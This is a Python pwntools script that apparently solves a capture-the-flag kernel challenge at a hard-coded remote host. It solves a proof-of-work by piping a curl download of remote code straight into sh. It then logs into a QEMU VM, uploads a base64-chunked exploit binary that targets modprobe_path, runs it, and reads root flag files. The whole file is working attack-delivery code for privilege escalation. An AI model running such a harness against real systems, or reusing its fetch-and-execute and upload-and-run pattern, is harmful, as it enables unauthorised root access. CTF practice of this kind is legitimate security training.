#!/usr/bin/env python3
from pwn import *
import base64
import time
import subprocess
import re

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    """Solve proof of work challenge"""
    match = re.search(r'curl -sSfL https://pwn.red/pow \| sh -s (.+)', challenge)
    if not match:
        print(f"[-] Cannot parse PoW challenge: {challenge}")
        return None

    pow_args = match.group(1)
    print(f"[*] Solving PoW...")

    try:
        result = subprocess.run(
            f"curl -sSfL https://pwn.red/pow | sh -s {pow_args}",
            shell=True, capture_output=True, timeout=120
        )
        solution = result.stdout.decode().strip()
        print(f"[*] PoW solved")
        return solution
    except Exception as e:
        print(f"[-] PoW solving failed: {e}")
        return None

def main():
    # Read compressed exploit binary (dynamic linked, much smaller)
    with open("solve17d.gz", "rb") as f:
        exploit_data = f.read()

    b64_data = base64.b64encode(exploit_data).decode()
    print(f"[*] Compressed exploit: {len(exploit_data)} bytes, base64: {len(b64_data)} bytes")

    io = remote(HOST, PORT)

    # Handle proof of work
    data = io.recvuntil(b"solution:", timeout=60).decode()
    print("[*] Received PoW challenge")

    solution = solve_pow(data)
    if not solution:
        print("[-] Failed to solve PoW")
        io.close()
        return

    io.sendline(solution.encode())

    print("[*] Waiting for QEMU to boot (~30s)...")

    # Wait for buildroot login prompt
    try:
        io.recvuntil(b"buildroot login:", timeout=120)
    except:
        print("[-] Timeout waiting for login prompt")
        io.close()
        return

    print("[*] Logging in as ctf...")
    io.sendline(b"ctf")

    # Wait for shell to be ready
    time.sleep(4)

    # Drain any pending output
    try:
        io.recv(timeout=1)
    except:
        pass

    print("[*] Uploading exploit...")

    # Clear any existing file
    io.sendline(b"rm -f /tmp/e.gz.b64 /tmp/e.gz /tmp/e")
    time.sleep(0.3)

    # Upload base64 in chunks
    chunk_size = 500
    chunks = [b64_data[i:i+chunk_size] for i in range(0, len(b64_data), chunk_size)]

    for i, chunk in enumerate(chunks):
        io.sendline(f"echo -n '{chunk}' >> /tmp/e.gz.b64".encode())
        time.sleep(0.15)
        if i % 100 == 99:
            print(f"[*] Uploaded {i+1}/{len(chunks)} chunks...")

    time.sleep(1)

    print("[*] Decoding and preparing...")

    # Wait for uploads to finish
    time.sleep(3)

    # Drain any pending output
    try:
        io.recv(timeout=2)
    except:
        pass

    io.sendline(b"base64 -d /tmp/e.gz.b64 > /tmp/e.gz && echo DECODE_DONE")
    time.sleep(2)
    io.sendline(b"gunzip -f /tmp/e.gz && echo UNZIP_DONE")
    time.sleep(2)
    io.sendline(b"chmod +x /tmp/e && echo CHMOD_DONE")
    time.sleep(1)

    # Verify
    io.sendline(b"ls -la /tmp/e && file /tmp/e")
    time.sleep(2)

    # Drain output and look for confirmation
    try:
        output = io.recv(timeout=3)
        output_str = output.decode(errors='ignore')
        print(f"[*] Prep output: ...{output_str[-500:]}")
        if "ELF" not in output_str:
            print("[!] Warning: ELF not detected in file output")
    except:
        pass

    print("[*] Running exploit (searching for modprobe_path)...")
    io.sendline(b"/tmp/e")

    # Wait for exploit to complete - coarse search should be faster
    time.sleep(300)

    print("[*] Checking results...")
    io.sendline(b"echo '=== RESULTS ==='")
    io.sendline(b"cat /tmp/f 2>/dev/null || echo 'No /tmp/f'")
    io.sendline(b"cat /tmp/flag* 2>/dev/null || echo 'No flag in /tmp'")
    io.sendline(b"cat /root/flag* 2>/dev/null || echo 'Cannot read /root/flag'")
    io.sendline(b"ls -la /tmp/")
    io.sendline(b"echo '=== END ==='")

    time.sleep(5)

    # Get all output
    try:
        final_output = io.recv(timeout=10)
        print(f"\n=== OUTPUT ===\n{final_output.decode(errors='ignore')}\n=== END ===")
    except:
        pass

    io.interactive()

if __name__ == "__main__":
    main()
